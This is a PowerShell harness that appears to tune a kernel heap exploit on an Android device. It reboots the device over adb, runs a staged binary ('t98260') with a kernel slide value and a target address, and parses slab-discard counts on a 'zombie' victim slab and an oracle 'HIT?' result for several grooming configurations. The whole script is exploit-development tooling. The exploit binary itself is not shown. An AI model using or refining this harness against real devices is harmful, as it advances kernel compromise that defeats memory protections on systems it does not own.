# Cold-boot-per-config measurement of the 98260 victim-slab discard.
# Each config: reboot -> one round -> report the harness's posix N -> M.
# With a fresh boot the pre-round cache state is comparable, so the drop is a
# clean per-config number (chunks == 14 means "14 chunk slabs"; 15+ means the
# victim slab was discarded too).
param(
    [string]$Configs = "msf-chunks=14,drain-wait=0;msf-chunks=14,drain-wait=80;msf-chunks=14,drain-wait=300",
    [string]$Slide = "16b7880000"
)

function Wait-Device {
    for ($i = 0; $i -lt 90; $i++) {
        $d = (adb devices 2>$null) -join ' '
        if ($d -match '\tdevice') {
            $b = (adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { return $true }
        }
        Start-Sleep -Seconds 3
    }
    return $false
}

foreach ($cfg in ($Configs -split ';')) {
    adb reboot | Out-Null
    Start-Sleep -Seconds 8
    if (-not (Wait-Device)) { Write-Output "$cfg BOOT_FAILED"; continue }
    Start-Sleep -Seconds 6      # let system daemons settle a moment
    $args = ($cfg -split ',' | ForEach-Object { "--" + ($_ -replace '=', ' ') }) -join ' '
    $out = (adb shell "/data/local/tmp/t98260 --slide $Slide --rounds 1 --target addr:0x1 --tail 600 $args" 2>&1) -join "`n"
    $n = ''; $m = ''
    if ($out -match 'slab\[zombie\][^\n]*slabs=(\d+)') { $n = $Matches[1] }
    if ($out -match 'window: posix (\d+) -> (\d+)') { $n = $Matches[1]; $m = $Matches[2] }
    $drop = ''
    if ($n -ne '' -and $m -ne '') { $drop = [int]$m - [int]$n }
    $hit = if ($out -match 'oracle unchanged') { 'miss' } else { 'HIT?' }
    Write-Output "$cfg | posix $n -> $m (drop $drop) | $hit"
}
